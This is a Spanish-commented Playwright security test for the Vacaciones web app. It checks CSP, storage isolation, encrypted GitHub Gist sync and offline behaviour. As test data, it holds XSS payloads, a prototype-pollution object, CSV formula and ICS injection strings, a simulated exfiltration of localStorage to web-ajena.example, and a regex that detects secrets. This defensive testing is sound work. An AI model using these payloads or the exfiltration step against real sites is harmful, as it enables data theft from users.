"""Prueba de seguridad y de uso normal de la app Vacaciones.

Se ejecuta sola en GitHub Actions (.github/workflows/seguridad.yml) y también a mano:

    pip install playwright && python -m playwright install chromium
    python tests/security_test.py

Qué comprueba:
  * Estática: CSP, sin scripts en línea, sin innerHTML/eval, sin leer claves de otras apps,
    service worker con caché propia, y que no hay tokens ni contraseñas en el repositorio ni en su historial.
  * En el navegador, con un token de Habitica FALSO y secretos FALSOS de otras apps guardados:
    la app no los lee ni los envía; la contraseña de Vacaciones (falsa) no queda guardada en ningún sitio;
    XSS con copias y textos maliciosos; CSV/ICS sin fórmulas ni campos inyectados; no funciona dentro de
    un iframe de otra web; sincronización con un GitHub simulado; migración desde la versión antigua;
    uso sin conexión con el service worker.
Sale con código 1 si algo falla.
"""
import contextlib, functools, http.server, json, os, re, secrets, shutil, socket, subprocess, sys, tempfile, threading, time
from urllib.parse import urlparse

from playwright.sync_api import sync_playwright

REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
HAB_TOKEN = "HABITICA-FAKE-TOKEN-7f3a9c21"                      # token de Habitica de la app Hábitos (falso)
HAB_GH_TOKEN = "github_pat_FAKEHABITOS0000000000000000000000000"  # token de GitHub guardado por otra app (falso)
OTHER_PASS = "OTRA-APP-PASS-FALSA-55"                              # contraseña guardada por otra app (falsa)
VAC_TOKEN = "github_pat_FAKEVACACIONES111111111111111111111111"   # token de GitHub de Vacaciones (falso)
VAC_PASS = "VAC-FAKE-PASS-9x8y7z"                                  # contraseña de cifrado de Vacaciones (falsa)
SECRETS_OF_OTHERS = [HAB_TOKEN, HAB_GH_TOKEN, OTHER_PASS]
OWN_LS = {"vacaciones_v1", "vacaciones_v1_ui", "vacaciones_v1_sync"}  # _sync: solo para migrar la versión antigua
OWN_IDB = {"vacaciones_v1_sec"}

failures = []
def check(cond, msg):
    print(("  OK   " if cond else "  FALLO ") + msg)
    if not cond:
        failures.append(msg)

# ---------------------------------------------------------------- estática
def static_checks():
    print("\n[1] Revisión estática")
    read = lambda f: open(os.path.join(REPO, f), encoding="utf-8").read()
    html, app, theme, sw = read("index.html"), read("app.js"), read("theme.js"), read("sw.js")
    m = re.search(r'<meta http-equiv="Content-Security-Policy" content="([^"]+)"', html)
    check(bool(m), "index.html tiene CSP en <meta>")
    csp = m.group(1) if m else ""
    check("script-src 'self'" in csp and "unsafe-inline" not in csp and "unsafe-eval" not in csp, "CSP: solo scripts propios, sin unsafe-inline/unsafe-eval")
    check("default-src 'none'" in csp and "object-src 'none'" in csp and "base-uri 'none'" in csp, "CSP: default-src, object-src y base-uri en 'none'")
    hosts = set(re.findall(r"https://[^\s;']+", csp))
    check(hosts <= {"https://api.github.com", "https://gist.githubusercontent.com", "https://datos.madrid.es"}, f"CSP: solo dominios necesarios {sorted(hosts)}")
    r = subprocess.run([sys.executable, os.path.join(REPO, "tools", "actualizar-huellas.py"), "--comprobar"], capture_output=True, text=True)
    check(r.returncode == 0, "CSP: huellas SHA-256 e integrity al día (tools/actualizar-huellas.py)")
    check(len(re.findall(r"'sha256-[A-Za-z0-9+/=]{44}'", csp)) == 2, "CSP: huellas de los dos scripts propios")
    check(len(re.findall(r'integrity="sha256-', html)) == 3, "index.html: app.js, theme.js y styles.css con integrity")
    check('<meta name="referrer" content="no-referrer">' in html, "index.html: no envía la dirección de origen (referrer)")
    scripts = re.findall(r"<script([^>]*)>(.*?)</script>", html, re.S)
    check(all('src="' in a and not body.strip() for a, body in scripts), "index.html sin scripts en línea")
    check(not re.search(r'(src|href)="(https?:)?//', html), "index.html no carga nada de otras webs (CDN, fuentes…)")
    check("<style" not in html and " style=" not in html and re.search(r"\son\w+=", html) is None, "index.html sin estilos ni manejadores en línea")
    for name, code in (("app.js", app), ("theme.js", theme)):
        check(not re.search(r"\.innerHTML|\.outerHTML|insertAdjacentHTML|document\.write|\beval\(|new Function", code), f"{name}: sin innerHTML/eval")
        check(not re.search(r"localStorage\.key\(|localStorage\.length|Object\.(keys|entries|values)\(localStorage\)|localStorage\[|indexedDB\.databases|caches\.keys\(\)", code), f"{name}: no recorre el almacenamiento de otras apps")
        keys = set(re.findall(r"localStorage\.(?:getItem|setItem|removeItem)\(\s*'([^']+)'", code))
        check(keys <= OWN_LS, f"{name}: solo usa claves propias de localStorage {sorted(keys)}")
        check(not re.search(r"habitos|habitica|revisor|despensa|maleta", code, re.I), f"{name}: no menciona claves de otras apps")
        check("rel:'noopener'" not in code, f"{name}: enlaces externos con noopener noreferrer")
        ext = set(re.findall(r"https://[a-z0-9.-]+", code))
        check(ext <= {"https://api.github.com", "https://datos.madrid.es", "https://datos.gob.es", "https://gist.githubusercontent.com"}, f"{name}: dominios usados {sorted(ext)}")
    check(re.search(r'const CACHE = "vacaciones-v\d+"', sw) is not None, "sw.js: caché con nombre propio vacaciones-vN")
    check("caches.match(" not in sw and "k.startsWith(\"vacaciones-\")" in sw, "sw.js: no lee ni borra cachés de otras apps")
    check("url.pathname.startsWith(SCOPE)" in sw, "sw.js: solo intercepta archivos de su carpeta")
    # secretos en archivos y en el historial de git
    pat = re.compile(r"(github_pat_[A-Za-z0-9_]{60,}|ghp_[A-Za-z0-9]{36}|gho_[A-Za-z0-9]{36}|-----BEGIN [A-Z ]*PRIVATE KEY|AKIA[0-9A-Z]{16}|xox[abp]-[A-Za-z0-9-]{10,})")
    found = []
    for root, dirs, files in os.walk(REPO):
        dirs[:] = [d for d in dirs if d not in (".git", "node_modules")]
        for f in files:
            p = os.path.join(root, f)
            try:
                txt = open(p, encoding="utf-8", errors="ignore").read()
            except OSError:
                continue
            found += [f"{os.path.relpath(p, REPO)}: {x[:12]}…" for x in pat.findall(txt)]
    check(not found, "sin tokens ni claves en los archivos" + (f" {found}" if found else ""))
    if os.path.isdir(os.path.join(REPO, ".git")):
        log = subprocess.run(["git", "-C", REPO, "log", "-p", "--all"], capture_output=True, text=True, errors="ignore").stdout
        hist = pat.findall(log)
        check(not hist, "sin tokens ni claves en el historial de git" + (f" ({len(hist)} encontrados: NO reescribas el historial, revoca el token)" if hist else ""))

# ---------------------------------------------------------------- servidor local y GitHub simulado
def free_port():
    with contextlib.closing(socket.socket()) as s:
        s.bind(("127.0.0.1", 0)); return s.getsockname()[1]

class QuietHandler(http.server.SimpleHTTPRequestHandler):
    def log_message(self, *a): pass

def serve(root):
    port = free_port()
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", port), functools.partial(QuietHandler, directory=root))
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv, port

class FakeGitHub:
    CORS = {"Access-Control-Allow-Origin": "*", "Access-Control-Allow-Headers": "*", "Access-Control-Allow-Methods": "GET,POST,PATCH,OPTIONS"}
    def __init__(self, token):
        self.token, self.gists, self.requests = token, {}, []
    def reply(self, route, status, body):
        route.fulfill(status=status, headers=dict(self.CORS, **{"Content-Type": "application/json"}), body=json.dumps(body))
    def api(self, route, request):
        self.requests.append({"url": request.url, "headers": dict(request.headers), "body": request.post_data or ""})
        if request.method == "OPTIONS":
            return route.fulfill(status=204, headers=self.CORS)
        if request.headers.get("authorization") != "Bearer " + self.token:
            return self.reply(route, 401, {"message": "Bad credentials"})
        path, method = urlparse(request.url).path, request.method
        body = json.loads(request.post_data) if request.post_data else {}
        if path == "/gists" and method == "GET":
            return self.reply(route, 200, [{"id": i, "created_at": g["created_at"], "files": {n: {"filename": n} for n in g["files"]}} for i, g in self.gists.items()])
        if path == "/gists" and method == "POST":
            gid = secrets.token_hex(16)
            self.gists[gid] = {"created_at": time.strftime("%Y-%m-%dT%H:%M:%SZ"), "files": {n: f["content"] for n, f in body["files"].items()}, "public": body.get("public")}
            return self.reply(route, 201, {"id": gid})
        m = re.fullmatch(r"/gists/([0-9a-f]+)", path)
        if m and m.group(1) in self.gists:
            g = self.gists[m.group(1)]
            if method == "PATCH":
                for n, f in body["files"].items():
                    g["files"][n] = f["content"]
            return self.reply(route, 200, {"id": m.group(1), "files": {n: {"filename": n, "content": c, "truncated": False, "raw_url": f"https://gist.githubusercontent.com/x/{m.group(1)}/raw/{n}"} for n, c in g["files"].items()}})
        return self.reply(route, 404, {"message": "Not Found"})

INSTRUMENT = r"""
(() => {
  const L = window.__secLog = {reads: [], writes: [], enum: 0, idb: [], cache: [], csp: []};
  const P = Storage.prototype;
  const gi = P.getItem, si = P.setItem, ri = P.removeItem, ki = P.key;
  P.getItem = function (k) { L.reads.push(String(k)); return gi.call(this, k); };
  P.setItem = function (k, v) { L.writes.push(String(k)); return si.call(this, k, v); };
  P.removeItem = function (k) { L.writes.push(String(k)); return ri.call(this, k); };
  P.key = function (i) { L.enum++; return ki.call(this, i); };
  const len = Object.getOwnPropertyDescriptor(P, 'length');
  Object.defineProperty(P, 'length', {configurable: true, get() { L.enum++; return len.get.call(this); }});
  const op = IDBFactory.prototype.open; IDBFactory.prototype.open = function (n, ...a) { L.idb.push(String(n)); return op.call(this, n, ...a); };
  if (IDBFactory.prototype.databases) { const d = IDBFactory.prototype.databases; IDBFactory.prototype.databases = function () { L.enum++; return d.call(this); }; }
  if (window.CacheStorage) {
    const co = CacheStorage.prototype.open; CacheStorage.prototype.open = function (n) { L.cache.push(String(n)); return co.call(this, n); };
    const ck = CacheStorage.prototype.keys; CacheStorage.prototype.keys = function () { L.enum++; return ck.call(this); };
    const cm = CacheStorage.prototype.match; CacheStorage.prototype.match = function (...a) { L.cache.push('*todas*'); return cm.apply(this, a); };
  }
  document.addEventListener('securitypolicyviolation', e => L.csp.push(e.violatedDirective + ' ' + e.blockedURI));
})();
"""

def plant_foreign_secrets(page, base):
    """Simula las otras apps del dominio: deja sus secretos (falsos) en localStorage e IndexedDB."""
    page.goto(base + "/plant.html")
    page.evaluate("""([hab, ghtok, pass]) => new Promise(res => {
        localStorage.setItem('habitos_v1_hab', JSON.stringify({userId: 'u-1', apiToken: hab}));
        localStorage.setItem('habitos_v1_sync', JSON.stringify({token: ghtok, pass: pass, gistId: 'abcdef0123456789abcd'}));
        localStorage.setItem('revisor_v1_sync', JSON.stringify({token: ghtok, pass: pass}));
        const r = indexedDB.open('habitos_v1_db', 1);
        r.onupgradeneeded = () => r.result.createObjectStore('kv');
        r.onsuccess = () => { const tx = r.result.transaction('kv', 'readwrite'); tx.objectStore('kv').put(hab, 'habToken'); tx.oncomplete = () => { r.result.close(); res(); }; };
    })""", [HAB_TOKEN, HAB_GH_TOKEN, OTHER_PASS])

def storage_dump(page):
    """Todo lo guardado en el navegador de este origen (localStorage + IndexedDB propia), como texto."""
    return page.evaluate("""async () => {
        // la propia prueba recorre el almacenamiento: no debe contar como acceso de la app
        const saved = JSON.stringify(window.__secLog || {});
        const out = {ls: {}, idb: null, keys: []};
        for (let i = 0; i < localStorage.length; i++) { const k = localStorage.key(i); out.ls[k] = localStorage.getItem(k); }
        out.idb = await new Promise(res => { const r = indexedDB.open('vacaciones_v1_sec');
          r.onsuccess = () => { const db = r.result; if (!db.objectStoreNames.contains('kv')) { db.close(); return res({}); }
            const tx = db.transaction('kv'), st = tx.objectStore('kv'), o = {}; const c = st.openCursor();
            c.onsuccess = () => { const cur = c.result; if (cur) { const v = cur.value;
                o[cur.key] = JSON.stringify(v, (k, x) => { if (typeof CryptoKey !== 'undefined' && x instanceof CryptoKey) { out.keys.push(x.extractable); return {CryptoKey: x.type, extractable: x.extractable, alg: x.algorithm.name}; } return x; });
                cur.continue(); } else { db.close(); res(o); } }; };
          r.onerror = () => res({}); });
        if (window.__secLog) Object.assign(window.__secLog, JSON.parse(saved));
        return out; }""")

def assert_own_access(page, label):
    log = page.evaluate("window.__secLog")
    bad_reads = sorted({k for k in log["reads"] + log["writes"] if k not in OWN_LS})
    check(not bad_reads, f"{label}: solo lee/escribe sus claves de localStorage" + (f" (leyó {bad_reads})" if bad_reads else ""))
    check(log["enum"] == 0, f"{label}: no recorre el almacenamiento (claves, bases, cachés)")
    check(set(log["idb"]) <= OWN_IDB, f"{label}: solo abre su IndexedDB {sorted(set(log['idb']))}")
    check(all(c.startswith("vacaciones-") for c in log["cache"]), f"{label}: solo usa su caché {sorted(set(log['cache']))}")
    check(not log["csp"], f"{label}: sin violaciones de CSP {log['csp'][:3]}")

def wait_sync_ok(page, timeout=20000):
    page.wait_for_function("() => typeof syncRt !== 'undefined' && syncCfg && syncRt.status === 'ok' && !syncRt.busy && syncCfg.lastSync", timeout=timeout)
    page.wait_for_timeout(500)  # deja terminar el guardado en IndexedDB

REAL = "https://carlosmera10.github.io"
APP = REAL + "/vacaciones/"
EVIL = "https://web-ajena.example"
MIME = {".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".json": "application/json", ".png": "image/png", ".webmanifest": "application/manifest+json"}
def serve_real(route, req):
    """Sirve los archivos del repositorio como si fuera carlosmera10.github.io (la dirección real)."""
    path = urlparse(req.url).path
    if path == "/plant.html":
        return route.fulfill(status=200, headers={"Content-Type": "text/html"}, body="<!doctype html><title>otra app del dominio</title>")
    if path.startswith("/vacaciones/"):
        rel = path[len("/vacaciones/"):] or "index.html"
        f = os.path.normpath(os.path.join(REPO, rel))
        if f.startswith(REPO + os.sep) and os.path.isfile(f) and ".git" not in f.split(os.sep):
            return route.fulfill(status=200, headers={"Content-Type": MIME.get(os.path.splitext(f)[1], "application/octet-stream")}, body=open(f, "rb").read())
    return route.fulfill(status=404, body="no encontrado")

def new_context(browser, gh, sw="block", requests=None, bypass_csp=False):
    ctx = browser.new_context(service_workers=sw, accept_downloads=True, bypass_csp=bypass_csp)
    ctx.add_init_script(INSTRUMENT)
    ctx.route("https://api.github.com/**", gh.api)
    ctx.route("https://gist.githubusercontent.com/**", lambda route, req: route.fulfill(status=404))
    def other(route, req):  # cualquier otro dominio externo: se registra y se bloquea
        if requests is not None:
            requests.append({"url": req.url, "headers": dict(req.headers), "body": req.post_data or ""})
        host = urlparse(req.url).hostname
        if host in ("127.0.0.1", "localhost"):
            return route.continue_()
        if host == "carlosmera10.github.io":
            return serve_real(route, req)
        if host == "web-ajena.example":
            return route.fulfill(status=200, headers={"Content-Type": "text/html"}, body=f'<!doctype html><title>web ajena</title><iframe id="f" src="{APP}" width="800" height="600"></iframe>')
        return route.abort()
    ctx.route(re.compile(r"^(?!https://(api\.github\.com|gist\.githubusercontent\.com)/).*"), other)
    return ctx

def xss_round(browser, gh, reqs, tmp, bypass):
    print("\n[6] XSS " + ("SIN CSP (prueba la limpieza de datos por sí sola)" if bypass else "CON CSP") + ": copia de seguridad, textos pegados, URL y almacenamiento")
    app = APP
    ctx5 = new_context(browser, gh, requests=reqs, bypass_csp=bypass); p5 = ctx5.new_page(); err5 = []; p5.on("pageerror", lambda e: err5.append(str(e)))
    p5.goto(app + "?x=%3Cimg%20src%3Dx%20onerror%3Dwindow.__pwned%3D9%3E#%3Cscript%3Ewindow.__pwned%3D8%3C/script%3E"); p5.wait_for_selector("#tabs button")
    evil = '<img src=x onerror="window.__pwned=1">'
    backup = {"app": "vacaciones", "v": 1,
              "settings": {"__proto__": {"polluted": 1}, "antig": "<b>x</b>", "plazos": {"vac": "<img src=x onerror=window.__pwned=11>", "ap": "02-30", "adic": {"x": 1}}},
              "entries": [{"id": "x1", "type": "otro", "label": "<script>window.__pwned=2</script>", "start": "2027-02-01", "end": "2027-02-02", "status": "plan", "note": evil, "updatedAt": "2026-12-01T00:00:00.000Z"},
                          {"id": "\"><img src=x onerror=window.__pwned=3>", "type": "vac", "start": "2027-02-03", "end": "2027-02-03"},
                          {"id": "x2", "type": "<svg onload=window.__pwned=4>", "start": "2027-02-08", "end": "2027-02-08", "note": "=HYPERLINK(\"http://malo\")", "status": "ok"},
                          {"id": "x3", "type": "otro", "label": "ICS\nATTENDEE:malo@malo", "start": "2027-02-10", "end": "2027-02-10", "note": "+1+2;-3\nX-INYECTADO:si", "status": "ok"}],
              "festivos": [{"id": "f-2027-02-15", "date": "2027-02-15", "name": '<svg onload="window.__pwned=5">', "type": "loc"}],
              "ttRules": [{"id": "r1", "from": "2026-01-01", "days": [0, 4, "<x>"]}], "ttOv": [], "yearCfg": []}
    path = os.path.join(tmp, "copia-maliciosa.json"); json.dump(backup, open(path, "w"))
    p5.evaluate("go('settings')"); p5.on("dialog", lambda d: d.accept())
    p5.set_input_files("input[type=file][accept^='.json']", path); p5.wait_for_timeout(400)
    for v in ["home", "year", "month", "plan", "list", "settings"]:
        p5.evaluate(f"go('{v}')"); p5.wait_for_timeout(100)
    p5.evaluate("ui.year=2027; ui.month=2; saveUi(); go('month')"); p5.wait_for_timeout(100)
    p5.evaluate("editEntry(live(state.entries).find(e=>e.id==='x1'))"); p5.wait_for_timeout(100); p5.evaluate("closeDlg()")
    p5.evaluate("go('settings'); importFestDlg(2027)"); p5.fill("#dlg textarea", '15 de mayo <img src=x onerror="window.__pwned=6">\n<script>window.__pwned=7</script> 1 de enero')
    p5.wait_for_timeout(500)
    check(p5.evaluate("window.__pwned === undefined"), "ningún texto malicioso se ejecuta")
    if not bypass:
        forced = p5.evaluate("""async () => {
            const s = document.createElement('script'); s.textContent = 'window.__forced = 1'; document.body.append(s);
            const i = document.createElement('img'); i.src = 'https://web-ajena.example/robo.png?d=' + encodeURIComponent(localStorage.getItem('vacaciones_v1') || ''); document.body.append(i);
            let sent = true; try { await fetch('https://web-ajena.example/robo', {method: 'POST', body: 'x'}); } catch (e) { sent = false; }
            await new Promise(r => setTimeout(r, 300)); i.remove(); s.remove();
            return {script: window.__forced === 1, sent}; }""")
        check(not forced["script"], "la CSP bloquea código metido a la fuerza en la página")
        check(not forced["sent"], "la CSP bloquea envíos de datos a otras webs")
        p5.evaluate("window.__secLog.csp = []")
    check(p5.evaluate("document.querySelectorAll('img,svg,iframe,object,embed').length === 0 && document.querySelectorAll('script').length === 2"), "no aparecen etiquetas inyectadas en la página")
    check(p5.evaluate("({}).polluted === undefined && !('polluted' in state.settings)"), "la copia no puede contaminar objetos (__proto__)")
    check(p5.evaluate("!live(state.entries).some(e=>e.id.includes('<')) && live(state.entries).every(e=>e.type in TYPES)"), "se descartan identificadores y tipos inválidos")
    check(p5.evaluate("state.settings.antig === '' && state.settings.plazos.vac === 'finfeb' && state.settings.plazos.adic === '01-31' && deadline(2026,'ap') === '2027-02-28'"), "se descartan ajustes con valores no válidos (también los plazos)")
    p5.evaluate("""localStorage.setItem('vacaciones_v1_ui', '{"__proto__":{"polluted":1},"view":"<img src=x onerror=window.__pwned=10>","year":"2027<svg>","month":99,"theme":"x"}')""")
    p5.reload(); p5.wait_for_selector("#tabs button")
    check(p5.evaluate("window.__pwned === undefined && ({}).polluted === undefined && ui.view==='home' && ui.month>=1 && ui.month<=12 && Number.isInteger(ui.year)"), "las preferencias de pantalla manipuladas se descartan")
    p5.evaluate("closeDlg()")

    print("\n[7] Exportaciones (CSV para Excel e ICS)" + (" sin CSP" if bypass else ""))
    p5.evaluate("go('list')")
    with p5.expect_download() as dl:
        p5.click("text=Excel (.csv)")
    csv = open(dl.value.path(), encoding="utf-8-sig").read()
    cells = re.findall(r'"((?:[^"]|"")*)"', csv)
    risky = [c for c in cells if re.match(r"[=+\-@\t\r]", c)]
    check(not risky and "\"'=HYPERLINK" in csv, f"CSV: lo que empieza por = + - @ lleva apóstrofo {risky[:2]}")
    with p5.expect_download() as dl:
        p5.click("text=Calendario (.ics)")
    ics = open(dl.value.path(), encoding="utf-8").read()
    check(not re.search(r"^(ATTENDEE|X-INYECTADO)", ics, re.M), "ICS: un texto no puede crear campos nuevos")
    check(not err5, f"sin errores de JavaScript {err5[:2]}")
    assert_own_access(p5, "XSS/exportación" + (" sin CSP" if bypass else ""))
    ctx5.close()


# ---------------------------------------------------------------- pruebas en navegador
def browser_checks():
    tmp = tempfile.mkdtemp()
    os.symlink(REPO, os.path.join(tmp, "vacaciones"))
    open(os.path.join(tmp, "plant.html"), "w").write("<!doctype html><title>otra app</title>")
    srv, port = serve(tmp)
    local, app_local = f"http://localhost:{port}", f"http://localhost:{port}/vacaciones/"
    base, app = REAL, APP  # las pruebas de ataque se hacen en la dirección real
    open(os.path.join(tmp, "evil.html"), "w").write(f'<!doctype html><title>web ajena</title><iframe id="f" src="{app}" width="800" height="600"></iframe>')
    gh = FakeGitHub(VAC_TOKEN)
    reqs = []
    with sync_playwright() as p:
        browser = p.chromium.launch()

        print("\n[2] Uso normal sin sincronizar, con secretos falsos de otras apps en el navegador")
        ctx = new_context(browser, gh, requests=reqs); page = ctx.new_page()
        errors = []; page.on("pageerror", lambda e: errors.append(str(e)))
        plant_foreign_secrets(page, base)
        page.goto(app); page.wait_for_selector("#tabs button")
        for v in ["home", "year", "month", "plan", "list", "settings"]:
            page.evaluate(f"go('{v}')"); page.wait_for_timeout(120)
        page.evaluate("go('month')"); page.click("text=+ Permiso"); page.wait_for_selector("#dlg[open]")
        page.fill("#dlg input[type=date] >> nth=0", "2027-03-01"); page.fill("#dlg input[type=date] >> nth=1", "2027-03-05")
        page.fill("#dlg input[placeholder='Playa, viaje…']", "SYNC-CHECK"); page.click("#dlg >> text=Guardar")
        page.wait_for_timeout(200)
        check(page.evaluate("live(state.entries).some(e=>e.note==='SYNC-CHECK')"), "se puede añadir un permiso desde el formulario")
        page.evaluate("ui.year=2027; ui.month=7; saveUi(); go('month')"); page.click("text=✦ Planificar periodo")
        page.evaluate("dayClick('2027-07-12'); dayClick('2027-07-25')"); page.wait_for_selector("#dlg >> text=Añadir al calendario como planificado")
        page.click("#dlg >> text=Añadir al calendario como planificado"); page.wait_for_timeout(200)
        check(page.evaluate("live(state.entries).filter(e=>e.status==='plan').length>0"), "«Planificar periodo» añade días planificados")
        check(page.evaluate("calcYear(2027).clsAll.sueltos<=5"), "el plan respeta el máximo de 5 días sueltos")
        page.evaluate("upsert('entries',{id:'fest16',type:'vac',start:'2027-08-12',end:'2027-08-18',status:'plan',cargo:2027,note:'',label:''}); ui.year=2027; ui.month=8; saveUi(); go('month')")
        lab16 = page.evaluate("(()=>{ const cell=[...document.querySelectorAll('.cell:not(.out)')].find(c=>c.querySelector('.n').textContent==='16'); return [...cell.querySelectorAll('.lab')].map(l=>l.className+'|'+l.textContent); })()")
        check(page.evaluate("habilesOf(live(state.entries).find(e=>e.id==='fest16')).length")==4 and all('cont' in x and x.endswith('|') for x in lab16),
              f"un festivo dentro de unas vacaciones no gasta día ni se pinta como día de vacaciones {lab16}")
        page.evaluate("remove('entries','fest16')")
        page.evaluate("dayClick && (startSel(), dayClick('2027-08-02'), dayClick('2027-08-29'))"); page.wait_for_selector("#dlg >> text=Añadir al calendario como planificado")
        page.click("#dlg >> text=Añadir al calendario como planificado"); page.wait_for_timeout(200)
        page.evaluate("openOptimizer(2027)"); page.wait_for_selector("#dlg >> text=Revisar el plan de 2027")
        before = page.evaluate("calcYear(2027).use.vac.plan+calcYear(2027).use.ap.plan+calcYear(2027).use.adic.plan")
        if page.locator("#dlg button:has-text('Aplicar esta propuesta'):not([disabled])").count():
            page.click("#dlg >> text=Aplicar esta propuesta"); page.wait_for_timeout(300)
        after = page.evaluate("calcYear(2027).use.vac.plan+calcYear(2027).use.ap.plan+calcYear(2027).use.adic.plan")
        check(after <= before and page.evaluate("calcYear(2027).W.filter(w=>w.lv==='error').length===0 && calcYear(2027).clsAll.sueltos<=5"), f"la revisión del año deja un plan válido sin gastar más ({before} → {after} días)")
        page.evaluate("closeDlg(); go('settings')"); page.fill("input[min='2028-01-01'] >> nth=0", "2028-03-15"); page.wait_for_timeout(200)
        check(page.evaluate("deadline(2027,'vac')==='2028-03-15' && deadline(2027,'ap')==='2028-02-29' && deadline(2027,'adic')==='2028-01-31'"), "plazos del año anterior por tipo de día")
        check(not errors, f"sin errores de JavaScript {errors[:2]}")
        assert_own_access(page, "uso normal")

        print("\n[3] Activar sincronización (GitHub simulado) con contraseña falsa")
        page.evaluate("go('settings')"); page.wait_for_selector("text=Activar sincronización")
        pw = page.locator("input[type=password]")
        pw.nth(0).fill(VAC_TOKEN); pw.nth(1).fill(VAC_PASS); pw.nth(2).fill(VAC_PASS)
        page.click("text=Activar sincronización"); wait_sync_ok(page)
        check(len(gh.gists) == 1 and all(g["public"] is False for g in gh.gists.values()), "crea un único Gist secreto")
        content = json.dumps(gh.gists)
        check("SYNC-CHECK" not in content and VAC_PASS not in content, "lo subido a GitHub va cifrado (ni datos ni contraseña en claro)")
        raw = storage_dump(page); dump = json.dumps(raw)
        check(VAC_PASS not in dump, "la contraseña de Vacaciones no queda guardada en localStorage ni en IndexedDB")
        check(VAC_TOKEN not in dump, "el token de GitHub no queda guardado en claro")
        check(len(raw["keys"]) >= 2 and not any(raw["keys"]), f"las llaves guardadas son no extraíbles {raw['keys']}")
        check("vacaciones_v1_sync" not in raw["ls"], "no quedan credenciales en localStorage")
        assert_own_access(page, "con sincronización")
        page.reload(); page.wait_for_selector("#tabs button"); wait_sync_ok(page)
        check(page.evaluate("!!syncCfg && syncCfg.token.length>0"), "al volver a abrir, la sincronización sigue activa sin pedir la contraseña")
        ctx.close()

        print("\n[4] Segundo dispositivo: misma contraseña recibe los datos; contraseña mala no")
        ctx2 = new_context(browser, gh, requests=reqs); p2 = ctx2.new_page(); p2.goto(app); p2.wait_for_selector("#tabs button")
        p2.evaluate("go('settings')"); pw = p2.locator("input[type=password]")
        pw.nth(0).fill(VAC_TOKEN); pw.nth(1).fill(VAC_PASS); pw.nth(2).fill(VAC_PASS); p2.click("text=Activar sincronización"); wait_sync_ok(p2)
        check(p2.evaluate("live(state.entries).some(e=>e.note==='SYNC-CHECK')"), "el segundo dispositivo recibe los datos")
        ctx2.close()
        ctx3 = new_context(browser, gh, requests=reqs); p3 = ctx3.new_page(); p3.goto(app); p3.wait_for_selector("#tabs button")
        p3.on("dialog", lambda d: d.dismiss())
        p3.evaluate("go('settings')"); pw = p3.locator("input[type=password]")
        pw.nth(0).fill(VAC_TOKEN); pw.nth(1).fill("otra-contraseña-mala"); pw.nth(2).fill("otra-contraseña-mala"); p3.click("text=Activar sincronización")
        p3.wait_for_selector(".err:has-text('contraseña')", timeout=20000)
        check(not p3.evaluate("live(state.entries).some(e=>e.note==='SYNC-CHECK')"), "con contraseña equivocada no se descifra nada")
        ctx3.close()

        print("\n[5] Migración desde la versión antigua (contraseña guardada tal cual)")
        ctx4 = new_context(browser, gh, requests=reqs); p4 = ctx4.new_page(); plant_foreign_secrets(p4, base)
        gid = next(iter(gh.gists))
        p4.evaluate("([t,pw,g]) => localStorage.setItem('vacaciones_v1_sync', JSON.stringify({token:t, pass:pw, gistId:g, lastSync:''}))", [VAC_TOKEN, VAC_PASS, gid])
        p4.goto(app); p4.wait_for_selector("#tabs button"); wait_sync_ok(p4)
        d4 = storage_dump(p4)
        check("vacaciones_v1_sync" not in d4["ls"] and VAC_PASS not in json.dumps(d4), "la contraseña antigua se convierte y se borra de localStorage")
        check(p4.evaluate("live(state.entries).some(e=>e.note==='SYNC-CHECK')"), "tras migrar, la sincronización funciona sin volver a escribir la contraseña")
        assert_own_access(p4, "migración")
        ctx4.close()

        for bypass in (True, False):
            xss_round(browser, gh, reqs, tmp, bypass)

        print("\n[8] Dentro de un iframe de otra web (clickjacking)")
        ctx6 = new_context(browser, gh, requests=reqs); p6 = ctx6.new_page()
        p6.goto(EVIL + "/"); p6.wait_for_timeout(1500)
        fr = next((f for f in p6.frames if "/vacaciones/" in f.url), None)
        hidden = fr is None or fr.evaluate("getComputedStyle(document.documentElement).display === 'none' && document.querySelectorAll('#tabs button').length === 0")
        check(hidden, "la app no se muestra ni funciona dentro de otra web")
        ctx6.close()

        print("\n[9] Service worker y uso sin conexión")
        ctx7 = new_context(browser, gh, sw="allow", requests=reqs); p7 = ctx7.new_page()
        # el service worker se prueba en localhost (las rutas simuladas no pasan por él)
        p7.goto(local + "/plant.html")  # otra app del dominio guarda su caché antes de que se instale el service worker
        p7.evaluate("caches.open('habitos-v9').then(c => c.put('/habitos/secreto.json', new Response('" + HAB_TOKEN + "')))")
        p7.goto(app_local); p7.wait_for_selector("#tabs button")
        p7.evaluate("navigator.serviceWorker.ready.then(()=>true)"); p7.reload(); p7.wait_for_selector("#tabs button")
        p7.wait_for_function("navigator.serviceWorker.controller !== null", timeout=15000)
        p7.wait_for_timeout(800)
        keys = p7.evaluate("caches.keys()")
        check("habitos-v9" in keys, "el service worker no borra la caché de otras apps")
        own = [k for k in keys if k.startswith("vacaciones-")]
        check(len(own) == 1, f"una sola caché propia {own}")
        urls = p7.evaluate("(async()=>{ const c=await caches.open('" + (own[0] if own else "x") + "'); return (await c.keys()).map(r=>new URL(r.url).pathname); })()")
        check(urls and all(u.startswith("/vacaciones/") for u in urls), f"solo guarda archivos de la app ({len(urls)})")
        ctx7.set_offline(True); p7.reload(); p7.wait_for_selector("#tabs button", timeout=10000)
        check(p7.evaluate("document.querySelectorAll('#tabs button').length") == 6, "funciona sin conexión")
        txt = p7.evaluate("document.body.innerText")
        check(HAB_TOKEN not in txt, "sin conexión no sirve contenido de otras apps")
        ctx7.close()

        print("\n[10] Conexiones")
        all_reqs = reqs + gh.requests
        blob = json.dumps(all_reqs)
        check(not any(s in blob for s in SECRETS_OF_OTHERS), "nunca envía secretos de otras apps")
        check(VAC_PASS not in blob, "nunca envía la contraseña de cifrado")
        ext = sorted({urlparse(r["url"]).hostname for r in all_reqs} - {"localhost", "127.0.0.1", "carlosmera10.github.io", "web-ajena.example"})
        check(set(ext) <= {"api.github.com", "gist.githubusercontent.com"}, f"solo se conecta a GitHub {ext}")
        auth_ok = all(r["headers"].get("authorization") in (None, "Bearer " + VAC_TOKEN) for r in gh.requests)
        check(auth_ok, "a GitHub solo le manda su propio token")
        browser.close()
    srv.shutdown(); shutil.rmtree(tmp, ignore_errors=True)

if __name__ == "__main__":
    static_checks()
    browser_checks()
